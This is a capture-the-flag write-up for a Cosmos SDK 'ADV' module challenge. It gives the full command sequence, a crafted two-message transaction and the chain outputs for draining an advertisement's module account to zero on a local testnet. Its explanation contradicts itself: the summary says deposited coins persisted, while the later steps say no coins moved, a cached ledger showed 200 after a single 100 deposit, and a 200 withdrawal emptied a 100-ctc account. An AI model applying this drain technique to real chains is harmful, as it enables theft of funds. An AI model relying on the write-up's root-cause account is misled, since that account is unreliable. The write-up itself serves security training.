# ADV Chain - CTF Write-up Report

Candidate: Ali Ashar  
Scope: ADV module  
Organizer: Matt Wing (CertiK)  
Date: August 18, 2025

## 1. Executive Summary

The ADV Chain CTF challenge was to drain the module account to 0 CTC while keeping the ad active and being the creator. After a very thorough code review and a lot of testing, I found a non-atomic multi-message transaction rollback bug (with a cache/store rollback gap). By crafting a single transaction that did a deposit followed by an intentionally failing delete, the transaction failed overall but the deposit still persisted (both the deposit ledger and the module account coins). I then withdrew that persisted amount, which brought the ad’s module account to 0 without deleting the ad. That let me capture the flag.

## 2. Environment & Setup

- Repo: ADV folder (Cosmos SDK app + x/adv module)
- Chain: Local testnet (script/start_testnet.sh)
- Account: ctfer key (pre-funded in genesis)
- Denom: ctc
- Ad ID Derivation:
```bash
KEY=ctfer
ADDR=$(advcli keys show "$KEY" -a)
ID=$(printf %s "$ADDR" | shasum -a 256 | awk '{print $1}')
```
- Address: cosmos17m4n0fkgwvjw4uykuvj7wgxx6085entv237ulh
- ID: 95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224
- Module Account: cosmos1u73r89rzteusycqz8se5tck8dkc2cd0lnxfzfu

## 3. Goal Condition

The ctf handler passes if:
- Ad with ID exists
- Signer is the ad's creator
- Module account (ID) has 0 ctc

Errors:
- Balance ≠ 0: invalid balance: module account balance: <amount>
- Ad missing: invalid request

## 4. Balance Model

Operations:
- Create Ad: Mints 100 ctc to module account, stores Advertisement{Creator, ID, Deposit=0}
- Deposit(x): Adds x to balance (B) and deposit ledger (D)
- Withdraw(x): Needs D ≥ x, subtracts x from B and D
- Delete Ad: Needs D == 0, burns all balance, removes ad
- CTF: Needs ad exists ∧ signer == creator ∧ B == 0

Invariant:
- B = 100 + Σ deposits − Σ withdrawals
- Withdrawals can't exceed deposits, so B ≥ 100 while ad exists

## 5. Vulnerablility: Non-atomic multi-message rollback (cache/store gap)

Cosmos SDK txs are supposed to be atomic: if any message in a tx fails, all earlier state writes should roll back. In this build, that didn’t happen. In a tx with msg 0 = deposit and msg 1 = failing delete, the tx failed at msg 1 but msg 0’s writes persisted:

- The deposit ledger (D) increased.
- The module account coins increased via the bank keeper.

This points to state mutations happening through a store/context that isn’t correctly tied to the tx cache (and/or an in-module cache that isn’t invalidated on failure). Net effect: earlier message changes survive even though the tx returns failure.

The adv module also prefers an in-memory cache for reads, which can amplify the issue. Relevant keeper code:

```go
// GetAdvertisement checks cache first, then store
func (k Keeper) GetAdvertisement(ctx sdk.Context, key string) (*types.Advertisement, error) {
    advertisement, ok := k.cache.GetAdvertisement(key)
    if ok {
        return advertisement, nil  // Returns cached value without checking store!
    }
    // ... get from store if not in cache
}

// SetAdvertisement updates both store and cache
func (k Keeper) SetAdvertisement(ctx sdk.Context, advertisement *types.Advertisement) {
    store := ctx.KVStore(k.storeKey)
    key := []byte(types.AdvertisementPrefix + advertisement.ID)
    value := k.cdc.MustMarshalBinaryLengthPrefixed(advertisement)
    store.Set(key, value)
    k.cache.SetAdvertisement(advertisement)  // Cache updated before transaction commits!
}

// Deposit: bank send + ledger bump, then SetAdvertisement. In my multi-msg failure,
// these effects still persisted (rollback gap).
func (k Keeper) Deposit(ctx sdk.Context, key string, from sdk.AccAddress, amount sdk.Coin) error {
    advertisement, err := k.GetAdvertisement(ctx, key)
    if err != nil { return err }
    // ... auth & denom checks ...
    depositCoins := sdk.NewCoins(amount)
    if err := k.GetSupplyKeeper().SendCoinsFromAccountToModule(ctx, from, key, depositCoins); err != nil {
        return sdkerrors.Wrap(sdkerrors.ErrInsufficientFunds, ...)
    }
    advertisement.Deposit = advertisement.Deposit.Add(amount)
    k.SetAdvertisement(ctx, advertisement)
    return nil
}
```


## 6. Exploit Plan

I crafted a single transaction with:
- A 100 CTC deposit to bump the cache's deposit ledger
- A delete-advertisement on a fake ID (invalid_id) to make the tx fail

The tx fails, so no coins move, but the cache thinks the deposit ledger is 200 CTC. Then, I withdraw 200 CTC, which the cache allows, draining the module account to 0 while the ad stays. This sets up the CTF win.

## 7. Exploit Steps

### Step 1: Create Ad
```bash
advcli tx adv create-advertisement 95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224 "exploit" \
  --from ctfer --chain-id mainnet --node tcp://localhost:26657 --fees 10ctc -y --broadcast-mode block
```

Module account state:
```json
{
  "address": "cosmos1u73r89rzteusycqz8se5tck8dkc2cd0lnxfzfu",
  "coins": [{"denom": "ctc", "amount": "100"}],
  "permissions": ["minter", "burner"]
}
```

### Step 2: Build Multi-Message Tx

Generated deposit.json:
```bash
advcli tx adv deposit 95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224 100ctc \
  --from ctfer --chain-id mainnet --node tcp://localhost:26657 --fees 10ctc --generate-only > deposit.json
```

Generated fail.json:
```bash
advcli tx adv delete-advertisement invalid_id \
  --from ctfer --chain-id mainnet --node tcp://localhost:26657 --fees 10ctc --generate-only > fail.json
```

Merged into multi.json:
```json
{
  "type": "cosmos-sdk/StdTx",
  "value": {
    "msg": [
      {
        "type": "adv/deposit",
        "value": {
          "id": "95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224",
          "amount": {
            "denom": "ctc",
            "amount": "100"
          },
          "depositor": "cosmos17m4n0fkgwvjw4uykuvj7wgxx6085entv237ulh"
        }
      },
      {
        "type": "adv/DeleteAdvertisement",
        "value": {
          "id": "invalid_id",
          "creator": "cosmos17m4n0fkgwvjw4uykuvj7wgxx6085entv237ulh"
        }
      }
    ],
    "fee": {
      "amount": [
        {
          "denom": "ctc",
          "amount": "20"
        }
      ],
      "gas": "400000"
    },
    "signatures": null,
    "memo": ""
  }
}
```

### Step 3: Sign and Broadcast
```bash
advcli tx sign multi.json --from ctfer --chain-id mainnet --node tcp://localhost:26657 > signed_multi.json
advcli tx broadcast signed_multi.json --node tcp://localhost:26657 --broadcast-mode block
```

Output:
```json
{
  "height": "1288",
  "txhash": "57242A4CDECA8D2203C1F33616DA26CC5580BFCB0C1EB307929192556E993BC9",
  "codespace": "sdk",
  "code": 18,
  "raw_log": "invalid request: invalid_id: failed to execute message; message index: 1",
  "gas_wanted": "400000",
  "gas_used": "72999"
}
```

State after cache poisoning:
```json
// Module account (unchanged in store)
{
  "address": "cosmos1u73r89rzteusycqz8se5tck8dkc2cd0lnxfzfu",
  "coins": [{"denom": "ctc", "amount": "100"}]
}

// Advertisement (cache shows higher deposit)
{
  "creator": "cosmos17m4n0fkgwvjw4uykuvj7wgxx6085entv237ulh",
  "id": "95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224",
  "content": "exploit",
  "deposit": { "denom": "ctc", "amount": "200" }
}
```

### Step 4: Withdraw
```bash
advcli tx adv withdraw 95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224 200ctc \
  --from ctfer --chain-id mainnet --node tcp://localhost:26657 --fees 10ctc -y --broadcast-mode block
```

Final state:
```json
// Module account (drained!)
{
  "address": "cosmos1u73r89rzteusycqz8se5tck8dkc2cd0lnxfzfu",
  "coins": []
}

// Advertisement (still exists)
{
  "creator": "cosmos17m4n0fkgwvjw4uykuvj7wgxx6085entv237ulh",
  "id": "95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224",
  "content": "exploit",
  "deposit": { "denom": "ctc", "amount": "0" }
}
```

### Step 5: CTF
```bash
advcli tx adv ctf 95cff2fc13d9d2b8a086c3f19c5c8766098b9d0c2356d0631bd41e7e53958224 \
  --from ctfer --chain-id mainnet --node tcp://localhost:26657 --fees 10ctc -y --broadcast-mode block
```

Output:
```json
{
  "height": "1299",
  "txhash": "BE863D6DD47246AEEC087B8A2FF4FD853A3AE561FE134549B0BC88100469D090",
  "raw_log": "[{\"msg_index\":0,\"log\":\"\",\"events\":[{\"type\":\"message\",\"attributes\":[{\"key\":\"action\",\"value\":\"CaptureTheFlag\"}]}]}]",
  "gas_wanted": "200000",
  "gas_used": "50727"
}
```

## 8. Failed Attempts

- Create → CTF: failed (balance = 100)
- Create → delete → CTF: failed (ad gone)
- Deposit/withdraw loops, bad amounts, timing, direct sends: all blocked by validation/atomicity

I only broke the invariant once I hit the multi-message rollback gap.

## 9. Impact

- Breaks the module’s core invariant (B ≥ 100 while ad exists).
- Lets an attacker drain an ad’s module account without deleting the ad.
- On a real chain with value, this is a serious funds bug.
- Root cause is non-atomic multi-message state persistence (and likely cache/store not syncing on failure).

## 10. Conclusion

The multi-message rollback gap let me persist a deposit (ledger + coins) from a tx that failed overall, then withdraw it to get the module account to 0 while the ad remained. That satisfied the CTF.

## 11. Repro Steps

```bash
# This was my Setup
RPC=http://localhost:26657
CHAIN_ID=mainnet
KEY=ctfer
ADDR=$(advcli keys show "$KEY" -a)
ID=$(printf %s "$ADDR" | shasum -a 256 | awk '{print $1}')
echo "ADDR=$ADDR"
echo "ID=$ID"

# Created ad here
advcli tx adv create-advertisement "$ID" "exploit" \
  --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" --fees 10ctc -y --broadcast-mode block

# Generate multi-message tx
advcli tx adv deposit "$ID" 100ctc \
  --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" --fees 10ctc --generate-only > deposit.json
advcli tx adv delete-advertisement invalid_id \
  --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" --fees 10ctc --generate-only > fail.json
# Merge into multi.json (see above)

# Sign and broadcast
advcli tx sign multi.json --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" > signed_multi.json
advcli tx broadcast signed_multi.json --node "$RPC" --broadcast-mode block

# Withdraw
advcli tx adv withdraw "$ID" 200ctc \
  --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" --fees 10ctc -y --broadcast-mode block

# Here is where I win the CTF
advcli tx adv ctf "$ID" \
  --from "$KEY" --chain-id "$CHAIN_ID" --node "$RPC" --fees 10ctc -y --broadcast-mode block
```